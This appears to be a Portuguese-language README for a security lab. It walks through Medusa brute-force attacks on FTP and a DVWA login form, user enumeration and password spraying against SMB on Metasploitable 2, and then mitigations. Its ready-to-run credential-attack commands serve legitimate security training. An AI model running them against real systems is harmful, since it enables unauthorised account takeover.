# Simulação de Ataques de Força Bruta com Medusa e Kali Linux

> [!WARNING]
> **Aviso Ético e Legal:** Todo o conteúdo, scripts e configurações deste repositório destinam-se exclusivamente a **fins educacionais e auditoria de segurança em ambientes controlados** (máquinas virtuais locais isoladas). Nunca execute testes de intrusão ou ataques de força bruta contra sistemas sem autorização explícita.

Projeto prático desenvolvido para demonstrar cenários de ataque de força bruta e *password spraying* utilizando **Kali Linux** e **Medusa** contra alvos intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), além de documentar evidências, validação de acessos e medidas concretas de mitigação.

---

## Sumário

- [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
- [Arquitetura do Laboratório](#arquitetura-do-laboratório)
- [Estrutura do Repositório](#estrutura-do-repositório)
- [Passo 1: Configuração da Rede e Reconhecimento](#passo-1-configuração-da-rede-e-reconhecimento)
- [Cenário 1: Força Bruta em FTP](#cenário-1-força-bruta-em-ftp)
- [Cenário 2: Automação em Formulário Web (DVWA)](#cenário-2-automação-em-formulário-web-dvwa)
- [Cenário 3: Password Spraying em SMB com Enumeração de Usuários](#cenário-3-password-spraying-em-smb-com-enumeração-de-usuários)
- [Medidas de Prevenção e Mitigação](#medidas-de-prevenção-e-mitigação)
- [Referências](#referências)

---

## Objetivos de Aprendizagem

- Compreender o funcionamento de ataques de força bruta e *password spraying* em serviços distintos (**FTP**, **Web** e **SMB**).
- Utilizar **Kali Linux**, **Nmap**, **enum4linux** e **Medusa** em ambiente controlado.
- Validar credenciais obtidas e documentar o processo técnico de forma clara e reproduzível.
- Propor e configurar contramedidas reais (Fail2Ban, endurecimento de Samba, MFA, *rate limiting*).

---

## Arquitetura do Laboratório

O ambiente utiliza duas máquinas virtuais no **VirtualBox** conectadas por uma rede **Host-Only (Placa Exclusiva de Hospedeiro)**, garantindo isolamento total da internet e da rede local física.

```mermaid
flowchart LR
    KALI["VM Atacante: Kali Linux<br/>(ex: 192.168.56.101)"]
    NET(("Rede VirtualBox<br/>Host-Only<br/>192.168.56.0/24"))
    META["VM Alvo: Metasploitable 2 + DVWA<br/>(ex: 192.168.56.102)"]

    KALI <--> NET <--> META
```

| Máquina | Papel | Sistema | Serviços Alvo |
| :--- | :--- | :--- | :--- |
| **Atacante** | Auditoria / Simulação | Kali Linux | Medusa, Nmap, enum4linux, ftp, smbclient |
| **Alvo** | Ambiente Vulnerável | Metasploitable 2 | vsftpd (21), Apache/DVWA (80), Samba SMB (139/445) |

---

## Estrutura do Repositório

```text
medusa-bruteforce-lab/
├── README.md                        # Documentação principal do projeto
├── LICENSE                          # Licença MIT
├── .gitignore
├── wordlists/
│   ├── users.txt                    # Lista enxuta de usuários para o laboratório
│   ├── passwords.txt                # Lista de senhas comuns para força bruta
│   └── spray_passwords.txt          # Lista reduzida para Password Spraying
├── scripts/
│   ├── 01_recon_nmap.sh             # Varredura de portas e versões (FTP, HTTP, SMB)
│   ├── 02_ftp_bruteforce.sh         # Ataque de força bruta FTP com Medusa
│   ├── 03_dvwa_web_form.sh          # Ataque ao formulário web do DVWA
│   └── 04_smb_enum_and_spray.sh     # Enumeração SMB + Password Spraying
├── mitigations/
│   ├── CHECKLIST_MITIGACAO.md       # Guia prático de prevenção por serviço
│   ├── fail2ban-jail.local          # Exemplo de proteção Fail2Ban (FTP/HTTP/SSH)
│   └── smb-hardening.conf           # Exemplo de hardening para /etc/samba/smb.conf
└── images/
    └── README.md                    # Guia para organizar suas capturas de tela
```

---

## Passo 1: Configuração da Rede e Reconhecimento

1. No **VirtualBox**, configure o Adaptador 1 de ambas as VMs como **Placa exclusiva de hospedeiro (Host-Only Adapter)**.
2. Verifique os endereços IP com `ip a` (no Kali) e `ifconfig` (no Metasploitable 2) e teste a conectividade:

```bash
ping -c 3 192.168.56.102
```

3. Execute o reconhecimento das portas e serviços com o Nmap (ou via [`scripts/01_recon_nmap.sh`](scripts/01_recon_nmap.sh)):

```bash
nmap -sV -sC -p 21,80,139,445 192.168.56.102
```

![Ambiente VirtualBox e Reconhecimento Nmap](images/01-lab-virtualbox-nmap.jpg)

---

## Cenário 1: Força Bruta em FTP

O serviço **FTP** (porta 21) trafega credenciais em texto claro e, sem proteção contra múltiplas tentativas, permite testar combinações de usuário e senha rapidamente.

### Execução com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

> Também disponível em [`scripts/02_ftp_bruteforce.sh`](scripts/02_ftp_bruteforce.sh).

**Parâmetros utilizados:**
- `-h`: IP do host alvo.
- `-U`: arquivo com a lista de usuários.
- `-P`: arquivo com a lista de senhas.
- `-M ftp`: módulo FTP do Medusa.
- `-t 4`: 4 *threads* simultâneas.
- `-f`: interrompe o ataque após encontrar a primeira credencial válida.

![Execução do Medusa contra FTP](images/02-medusa-ftp.jpg)

### Validação de Acesso

Após o Medusa reportar `ACCOUNT FOUND` (por exemplo, `msfadmin:msfadmin`), valide o acesso conectando ao servidor FTP:

```bash
ftp 192.168.56.102
```

![Validação de Login FTP](images/03-ftp-validacao.jpg)

---

## Cenário 2: Automação em Formulário Web (DVWA)

O **DVWA (Damn Vulnerable Web Application)** vem pré-instalado no Metasploitable 2 (`http://192.168.56.102/dvwa/`).

### Preparação

1. Acesse `http://192.168.56.102/dvwa/` no navegador do Kali Linux (credenciais padrão: `admin` / `password`).
2. Vá em **DVWA Security** e defina o nível como **Low**.
3. Abra as ferramentas de desenvolvedor (`F12` -> *Storage/Application* -> *Cookies*) e inspecione as requisições na aba *Network* para identificar parâmetros e o cookie `PHPSESSID`:

![Inspeção do Login DVWA no DevTools](images/04-dvwa-login-devtools.png)

### Execução com Medusa

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low" \
  -t 4 -f
```

> Também disponível em [`scripts/03_dvwa_web_form.sh`](scripts/03_dvwa_web_form.sh).

### Validação de Acesso

Teste a credencial encontrada diretamente no formulário `/dvwa/vulnerabilities/brute/` ou na tela de login do DVWA e confirme o acesso autenticado:

![Acesso Autenticado no DVWA](images/05-dvwa-autenticado.jpg)

---

## Cenário 3: Password Spraying em SMB com Enumeração de Usuários

Diferente da força bruta tradicional (muitas senhas contra 1 usuário), o **Password Spraying** testa **poucas senhas comuns contra muitos usuários**. Isso reduz drasticamente a chance de acionar bloqueios de conta (*account lockout*) em ambientes corporativos.

### 1. Enumeração de Usuários SMB

Antes do ataque, enumeramos os usuários válidos do alvo usando `enum4linux` (ou script NSE do Nmap):

```bash
enum4linux -U 192.168.56.102
```

Alternativa via Nmap:

```bash
nmap -p 139,445 --script smb-enum-users 192.168.56.102
```

![Enumeração SMB com enum4linux](images/06-smb-enum4linux.jpg)

### 2. Password Spraying com Medusa (`smbnt`)

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/spray_passwords.txt \
  -M smbnt \
  -e ns \
  -t 2
```

> Também disponível em [`scripts/04_smb_enum_and_spray.sh`](scripts/04_smb_enum_and_spray.sh).

**Observações:**
- `-e ns`: instrui o Medusa a testar também senha vazia (`n`) e senha igual ao nome de usuário (`s`).
- `-t 2`: baixa concorrência para simular um ataque mais discreto.

![Password Spraying SMB com Medusa](images/07-medusa-smb-spray.jpg)

### 3. Validação de Acesso

Valide as credenciais descobertas listando os compartilhamentos SMB:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

![Validação de Compartilhamentos SMB](images/08-smb-validacao.jpg)

---

## Medidas de Prevenção e Mitigação

| Vetor | Vulnerabilidade Explorada | Mitigações Recomendadas |
| :--- | :--- | :--- |
| **FTP (21)** | Texto claro, sem limite de tentativas, senhas padrão | Migrar para **SFTP/FTPS**, desabilitar login anônimo, aplicar **Fail2Ban** ([`mitigations/fail2ban-jail.local`](mitigations/fail2ban-jail.local)). |
| **Web / DVWA (80)** | Ausência de *rate limit*, CAPTCHA e proteção anti-CSRF | Aplicar **Rate Limiting** (Nginx/WAF), **CAPTCHA**, tokens anti-CSRF e **MFA**. |
| **SMB (139/445)** | Enumeração anônima, SMBv1 ativo, senhas fracas | Desabilitar **SMBv1**, exigir **SMB Signing**, bloquear acesso anônimo ([`mitigations/smb-hardening.conf`](mitigations/smb-hardening.conf)) e restringir portas no firewall. |

Consulte o guia completo em [`mitigations/CHECKLIST_MITIGACAO.md`](mitigations/CHECKLIST_MITIGACAO.md).

---

## Referências

- [Medusa – Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
